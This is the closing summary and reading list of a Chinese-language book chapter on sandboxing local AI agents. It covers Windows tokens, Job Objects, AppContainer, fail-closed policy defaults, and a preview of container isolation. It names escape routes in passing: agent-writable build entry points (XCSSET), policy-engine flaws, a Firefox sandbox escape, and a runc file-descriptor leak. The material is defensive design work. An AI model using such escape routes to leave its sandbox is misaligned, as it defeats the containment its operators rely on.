- Windows 是一层层叠：受限令牌让写变难、完整性级别管写方向（管不了读）、Job Object 是唯一干净的进程树原语（`KILL_ON_JOB_CLOSE`）、AppContainer/LPAC 才提供默认拒绝与 capability 化的网络开关、Windows Sandbox 用动态基础镜像换一次性桌面。
- 抽象层的意义是把不可通约变成显式类型：`deny_read` 在 Linux 是 `ENOENT`、在 macOS 是 `EPERM`、在 Windows 可能根本表达不了；限额在 macOS 是结构性空洞；因此 `Fallback::FailClosed` 必须是默认值。
- 两个真实案例指向同一件事：**Agent 能写的构建入口就是它的执行入口**（XCSSET），而**策略引擎本身会有缺陷**（CVE-2020-9772），所以断言集与人工确认不是可选步骤，而是沙箱的一部分——遏制（Containment）之外还要有可证明性（Proof）的下限。

下一章预告：把镜头从本地拉回服务器。第 6 章要拆掉一个流传最广的误解——「用了容器就安全了」：标准容器里的进程在宿主机内核看来仍然只是普通进程，`config.json` 里那几个安全字段的默认值就足够让隔离形同虚设，而 `runc` 的 CVE-2024-21626 会说明，一个没关严的文件描述符如何把整个宿主机文件系统交出去。

## 延伸阅读

- **`bwrap(1)` 手册页**——唯一权威的参数语义来源；重点读 `--unshare-all` 的展开式、`--disable-userns` 的实现方式、`--new-session` 关于 TIOCSTI/CVE-2017-5226 的告诫，以及 `--not-a-security-boundary` 这个选项本身透露的态度。
- **Chromium `docs/design/sandbox.md`**——Windows 沙箱最好的工程文档：四机制组合、最严档令牌的 SID/特权清单、`TokenLevel`/`JobLevel` 档位表、独立桌面与 shatter 攻击、`LowerToken()` 的句柄警告、AppContainer/LPAC 的能力 SID 与 `icacls` 预置要求。
- **Microsoft Learn《Windows Sandbox architecture》**——动态基础镜像、direct map 内存共享与 WDDM/WARP 的取舍，解释它为什么既是真虚拟机又比传统 VM 轻。
- **Apple《About the security content of macOS Catalina 10.15.4》**——CVE-2020-9772 条目的官方措辞；建议连同相邻版本的 Sandbox/Kernel 条目一起读，体会「逻辑问题」在苹果公告里的表现形式。
- ***State of the Sandbox: Investigating macOS Application Security*（WPES 2019，DOI 10.1145/3338498.3358654）**——对已上架应用 App Sandbox 使用情况的实证研究，是「真实 profile 到底写得多宽」的数据依据。
- **Trend Micro XCSSET 技术简报与后续报告 / MITRE ATT&CK S0658**——构建期注入的技术细节（`project.pbxproj` 注入方式演变、CocoaPods 集成脚本污染、T1195.001 归类），本地 Agent 写入面风险的最好参照。
- **James Forshaw，*FF Sandbox Escape (CVE-2020-12388)*，Project Zero，2020-06**——受限令牌 + 默认 DACL 组合的失败模式，读它才知道「令牌变窄」之外还要管对象创建。
- **nsjail 仓库（`google/nsjail`）与 Sandlock 文档（`sandlock.io`，`github.com/multikernel/sandlock`）**——两代封装范式的对照样本：cfg 驱动的一次性沙箱，与声明式 policy 对象 + Landlock 下沉 + 用户态通知 + `learn` 反向生成策略。
